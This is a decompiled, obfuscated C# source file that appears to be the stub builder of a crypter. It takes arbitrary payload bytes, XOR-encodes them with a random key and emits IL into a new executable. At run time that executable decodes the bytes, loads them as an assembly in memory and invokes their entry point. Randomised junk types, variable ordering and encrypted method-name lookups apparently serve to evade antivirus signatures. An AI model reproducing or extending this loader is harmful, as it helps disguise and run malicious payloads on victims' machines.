using System;
using System.IO;
using System.Reflection;
using System.Reflection.Emit;
using System.Text;

internal class Class9
{
	internal static readonly Random random_0 = smethod_35();

	internal static readonly Type[] type_0 = new Type[10]
	{
		smethod_9(typeof(void).TypeHandle),
		smethod_9(typeof(int).TypeHandle),
		smethod_9(typeof(uint).TypeHandle),
		smethod_9(typeof(long).TypeHandle),
		smethod_9(typeof(ulong).TypeHandle),
		smethod_9(typeof(short).TypeHandle),
		smethod_9(typeof(ushort).TypeHandle),
		smethod_9(typeof(float).TypeHandle),
		smethod_9(typeof(double).TypeHandle),
		smethod_9(typeof(bool).TypeHandle)
	};

	private static void smethod_0(ILGenerator ilgenerator_0, byte[] byte_0)
	{
		byte b = (byte)smethod_4(random_0, 1, 256);
		StringBuilder stringBuilder = smethod_5(byte_0.Length);
		for (int i = 0; i < byte_0.Length; i++)
		{
			smethod_6(stringBuilder, (char)(byte_0[i] ^ b));
		}
		string string_ = smethod_7((object)stringBuilder);
		LocalBuilder localBuilder_4;
		LocalBuilder localBuilder_2;
		LocalBuilder localBuilder_;
		LocalBuilder localBuilder_3;
		switch (smethod_8(random_0, 3))
		{
		case 1:
			localBuilder_4 = smethod_10(ilgenerator_0, smethod_9(typeof(object[]).TypeHandle));
			localBuilder_2 = smethod_10(ilgenerator_0, smethod_9(typeof(byte[]).TypeHandle));
			localBuilder_ = smethod_10(ilgenerator_0, smethod_9(typeof(string).TypeHandle));
			localBuilder_3 = smethod_10(ilgenerator_0, smethod_9(typeof(int).TypeHandle));
			break;
		default:
			localBuilder_3 = smethod_10(ilgenerator_0, smethod_9(typeof(int).TypeHandle));
			localBuilder_4 = smethod_10(ilgenerator_0, smethod_9(typeof(object[]).TypeHandle));
			localBuilder_ = smethod_10(ilgenerator_0, smethod_9(typeof(string).TypeHandle));
			localBuilder_2 = smethod_10(ilgenerator_0, smethod_9(typeof(byte[]).TypeHandle));
			break;
		case 0:
			localBuilder_ = smethod_10(ilgenerator_0, smethod_9(typeof(string).TypeHandle));
			localBuilder_2 = smethod_10(ilgenerator_0, smethod_9(typeof(byte[]).TypeHandle));
			localBuilder_3 = smethod_10(ilgenerator_0, smethod_9(typeof(int).TypeHandle));
			localBuilder_4 = smethod_10(ilgenerator_0, smethod_9(typeof(object[]).TypeHandle));
			break;
		}
		Label label_ = smethod_11(ilgenerator_0);
		Label label_2 = smethod_11(ilgenerator_0);
		smethod_12(ilgenerator_0, OpCodes.Ldstr, string_);
		ilgenerator_0.smethod_2(localBuilder_);
		ilgenerator_0.smethod_1(localBuilder_);
		smethod_13(ilgenerator_0, OpCodes.Callvirt, ((Class9)(object)smethod_9(typeof(string).TypeHandle)).method_0(Class178.smethod_0(24)));
		smethod_14(ilgenerator_0, OpCodes.Newarr, smethod_9(typeof(byte).TypeHandle));
		ilgenerator_0.smethod_2(localBuilder_2);
		smethod_15(ilgenerator_0, OpCodes.Ldc_I4_0);
		ilgenerator_0.smethod_2(localBuilder_3);
		smethod_16(ilgenerator_0, OpCodes.Br_S, label_);
		smethod_17(ilgenerator_0, label_2);
		ilgenerator_0.smethod_1(localBuilder_2);
		ilgenerator_0.smethod_1(localBuilder_3);
		ilgenerator_0.smethod_1(localBuilder_);
		ilgenerator_0.smethod_1(localBuilder_3);
		smethod_13(ilgenerator_0, OpCodes.Callvirt, ((Class9)(object)smethod_9(typeof(string).TypeHandle)).method_0(Class178.smethod_0(41)));
		smethod_18(ilgenerator_0, OpCodes.Ldc_I4_S, b);
		smethod_15(ilgenerator_0, OpCodes.Xor);
		smethod_15(ilgenerator_0, OpCodes.Conv_U1);
		smethod_15(ilgenerator_0, OpCodes.Stelem_I1);
		ilgenerator_0.smethod_1(localBuilder_3);
		smethod_15(ilgenerator_0, OpCodes.Ldc_I4_1);
		smethod_15(ilgenerator_0, OpCodes.Add);
		ilgenerator_0.smethod_2(localBuilder_3);
		smethod_17(ilgenerator_0, label_);
		ilgenerator_0.smethod_1(localBuilder_3);
		ilgenerator_0.smethod_1(localBuilder_);
		smethod_13(ilgenerator_0, OpCodes.Callvirt, ((Class9)(object)smethod_9(typeof(string).TypeHandle)).method_0(Class178.smethod_0(24)));
		smethod_16(ilgenerator_0, OpCodes.Blt_S, label_2);
		ilgenerator_0.smethod_1(localBuilder_2);
		smethod_13(ilgenerator_0, OpCodes.Call, ((Class9)(object)smethod_9(typeof(Assembly).TypeHandle)).method_1(Class178.smethod_0(54), new Type[1] { smethod_9(typeof(byte[]).TypeHandle) }));
		smethod_13(ilgenerator_0, OpCodes.Callvirt, ((Class9)(object)smethod_9(typeof(Assembly).TypeHandle)).method_0(Class178.smethod_0(63)));
		smethod_15(ilgenerator_0, OpCodes.Ldnull);
		smethod_15(ilgenerator_0, OpCodes.Ldc_I4_1);
		smethod_14(ilgenerator_0, OpCodes.Newarr, smethod_9(typeof(object).TypeHandle));
		smethod_19(ilgenerator_0, OpCodes.Stloc, localBuilder_4);
		smethod_19(ilgenerator_0, OpCodes.Ldloc, localBuilder_4);
		smethod_15(ilgenerator_0, OpCodes.Ldc_I4_0);
		smethod_15(ilgenerator_0, OpCodes.Ldarg_0);
		smethod_15(ilgenerator_0, OpCodes.Stelem_Ref);
		smethod_19(ilgenerator_0, OpCodes.Ldloc, localBuilder_4);
		smethod_13(ilgenerator_0, OpCodes.Callvirt, ((Class9)(object)smethod_9(typeof(MethodBase).TypeHandle)).method_1(Class178.smethod_0(84), new Type[2]
		{
			smethod_9(typeof(object).TypeHandle),
			smethod_9(typeof(object[]).TypeHandle)
		}));
		smethod_15(ilgenerator_0, OpCodes.Pop);
		smethod_15(ilgenerator_0, OpCodes.Ret);
	}

	private static void smethod_1(this ILGenerator ilgenerator_0, LocalBuilder localBuilder_0)
	{
		if (smethod_20((LocalVariableInfo)localBuilder_0) == 0)
		{
			smethod_15(ilgenerator_0, OpCodes.Ldloc_0);
		}
		else if (smethod_20((LocalVariableInfo)localBuilder_0) == 1)
		{
			smethod_15(ilgenerator_0, OpCodes.Ldloc_1);
		}
		else if (smethod_20((LocalVariableInfo)localBuilder_0) != 2)
		{
			if (smethod_20((LocalVariableInfo)localBuilder_0) == 3)
			{
				smethod_15(ilgenerator_0, OpCodes.Ldloc_3);
			}
			else
			{
				smethod_19(ilgenerator_0, OpCodes.Ldloc, localBuilder_0);
			}
		}
		else
		{
			smethod_15(ilgenerator_0, OpCodes.Ldloc_2);
		}
	}

	private static void smethod_2(this ILGenerator ilgenerator_0, LocalBuilder localBuilder_0)
	{
		if (smethod_20((LocalVariableInfo)localBuilder_0) == 0)
		{
			smethod_15(ilgenerator_0, OpCodes.Stloc_0);
		}
		else if (smethod_20((LocalVariableInfo)localBuilder_0) == 1)
		{
			smethod_15(ilgenerator_0, OpCodes.Stloc_1);
		}
		else if (smethod_20((LocalVariableInfo)localBuilder_0) == 2)
		{
			smethod_15(ilgenerator_0, OpCodes.Stloc_2);
		}
		else if (smethod_20((LocalVariableInfo)localBuilder_0) != 3)
		{
			smethod_19(ilgenerator_0, OpCodes.Stloc, localBuilder_0);
		}
		else
		{
			smethod_15(ilgenerator_0, OpCodes.Stloc_3);
		}
	}

	public static void smethod_3(byte[] byte_0, string string_0, PEFileKinds pefileKinds_0 = PEFileKinds.WindowApplication)
	{
		AssemblyName assemblyName_ = smethod_21(Class171.smethod_418());
		AssemblyBuilder assemblyBuilder_ = smethod_23(smethod_22(), assemblyName_, AssemblyBuilderAccess.Save);
		ModuleBuilder moduleBuilder_ = smethod_26(assemblyBuilder_, smethod_24(assemblyName_), smethod_25(smethod_24(assemblyName_), Class178.smethod_0(93)));
		int num = smethod_4(random_0, 5, 30);
		int num2 = smethod_8(random_0, num);
		MethodBuilder methodBuilder = null;
		for (int i = 0; i < num; i++)
		{
			TypeBuilder typeBuilder_ = Class171.smethod_5(moduleBuilder_);
			if (num2 == i)
			{
				methodBuilder = smethod_27(typeBuilder_, Class171.smethod_418(), MethodAttributes.Public | MethodAttributes.Static, smethod_9(typeof(void).TypeHandle), new Type[1] { smethod_9(typeof(string[]).TypeHandle) });
				smethod_0(smethod_28(methodBuilder), byte_0);
				smethod_30(methodBuilder, smethod_29(((Class9)(object)smethod_9(typeof(STAThreadAttribute).TypeHandle)).method_2(new Type[0]), new object[0]));
			}
			smethod_31(typeBuilder_);
		}
		smethod_32(assemblyBuilder_, (MethodInfo)methodBuilder, pefileKinds_0);
		smethod_33(assemblyBuilder_, smethod_25(smethod_24(assemblyName_), Class178.smethod_0(93)));
		smethod_34(smethod_25(smethod_24(assemblyName_), Class178.smethod_0(93)), string_0);
	}

	static int smethod_4(Random random_1, int int_0, int int_1)
	{
		return random_1.Next(int_0, int_1);
	}

	static StringBuilder smethod_5(int int_0)
	{
		return new StringBuilder(int_0);
	}

	static StringBuilder smethod_6(StringBuilder stringBuilder_0, char char_0)
	{
		return stringBuilder_0.Append(char_0);
	}

	static string smethod_7(object object_0)
	{
		return object_0.ToString();
	}

	static int smethod_8(Random random_1, int int_0)
	{
		return random_1.Next(int_0);
	}

	static Type smethod_9(RuntimeTypeHandle runtimeTypeHandle_0)
	{
		return Type.GetTypeFromHandle(runtimeTypeHandle_0);
	}

	static LocalBuilder smethod_10(ILGenerator ilgenerator_0, Type type_1)
	{
		return ilgenerator_0.DeclareLocal(type_1);
	}

	static Label smethod_11(ILGenerator ilgenerator_0)
	{
		return ilgenerator_0.DefineLabel();
	}

	static void smethod_12(ILGenerator ilgenerator_0, OpCode opCode_0, string string_0)
	{
		ilgenerator_0.Emit(opCode_0, string_0);
	}

	MethodInfo method_0(string string_0)
	{
		return ((Type)this).GetMethod(string_0);
	}

	static void smethod_13(ILGenerator ilgenerator_0, OpCode opCode_0, MethodInfo methodInfo_0)
	{
		ilgenerator_0.Emit(opCode_0, methodInfo_0);
	}

	static void smethod_14(ILGenerator ilgenerator_0, OpCode opCode_0, Type type_1)
	{
		ilgenerator_0.Emit(opCode_0, type_1);
	}

	static void smethod_15(ILGenerator ilgenerator_0, OpCode opCode_0)
	{
		ilgenerator_0.Emit(opCode_0);
	}

	static void smethod_16(ILGenerator ilgenerator_0, OpCode opCode_0, Label label_0)
	{
		ilgenerator_0.Emit(opCode_0, label_0);
	}

	static void smethod_17(ILGenerator ilgenerator_0, Label label_0)
	{
		ilgenerator_0.MarkLabel(label_0);
	}

	static void smethod_18(ILGenerator ilgenerator_0, OpCode opCode_0, byte byte_0)
	{
		ilgenerator_0.Emit(opCode_0, byte_0);
	}

	MethodInfo method_1(string string_0, Type[] type_1)
	{
		return ((Type)this).GetMethod(string_0, type_1);
	}

	static void smethod_19(ILGenerator ilgenerator_0, OpCode opCode_0, LocalBuilder localBuilder_0)
	{
		ilgenerator_0.Emit(opCode_0, localBuilder_0);
	}

	static int smethod_20(LocalVariableInfo localVariableInfo_0)
	{
		return localVariableInfo_0.LocalIndex;
	}

	static AssemblyName smethod_21(string string_0)
	{
		return new AssemblyName(string_0);
	}

	static AppDomain smethod_22()
	{
		return AppDomain.CurrentDomain;
	}

	static AssemblyBuilder smethod_23(AppDomain appDomain_0, AssemblyName assemblyName_0, AssemblyBuilderAccess assemblyBuilderAccess_0)
	{
		return appDomain_0.DefineDynamicAssembly(assemblyName_0, assemblyBuilderAccess_0);
	}

	static string smethod_24(AssemblyName assemblyName_0)
	{
		return assemblyName_0.Name;
	}

	static string smethod_25(string string_0, string string_1)
	{
		return string_0 + string_1;
	}

	static ModuleBuilder smethod_26(AssemblyBuilder assemblyBuilder_0, string string_0, string string_1)
	{
		return assemblyBuilder_0.DefineDynamicModule(string_0, string_1);
	}

	static MethodBuilder smethod_27(TypeBuilder typeBuilder_0, string string_0, MethodAttributes methodAttributes_0, Type type_1, Type[] type_2)
	{
		return typeBuilder_0.DefineMethod(string_0, methodAttributes_0, type_1, type_2);
	}

	static ILGenerator smethod_28(MethodBuilder methodBuilder_0)
	{
		return methodBuilder_0.GetILGenerator();
	}

	ConstructorInfo method_2(Type[] type_1)
	{
		return ((Type)this).GetConstructor(type_1);
	}

	static CustomAttributeBuilder smethod_29(ConstructorInfo constructorInfo_0, object[] object_0)
	{
		return new CustomAttributeBuilder(constructorInfo_0, object_0);
	}

	static void smethod_30(MethodBuilder methodBuilder_0, CustomAttributeBuilder customAttributeBuilder_0)
	{
		methodBuilder_0.SetCustomAttribute(customAttributeBuilder_0);
	}

	static Type smethod_31(TypeBuilder typeBuilder_0)
	{
		return typeBuilder_0.CreateType();
	}

	static void smethod_32(AssemblyBuilder assemblyBuilder_0, MethodInfo methodInfo_0, PEFileKinds pefileKinds_0)
	{
		assemblyBuilder_0.SetEntryPoint(methodInfo_0, pefileKinds_0);
	}

	static void smethod_33(AssemblyBuilder assemblyBuilder_0, string string_0)
	{
		assemblyBuilder_0.Save(string_0);
	}

	static void smethod_34(string string_0, string string_1)
	{
		File.Move(string_0, string_1);
	}

	static Random smethod_35()
	{
		return new Random();
	}
}
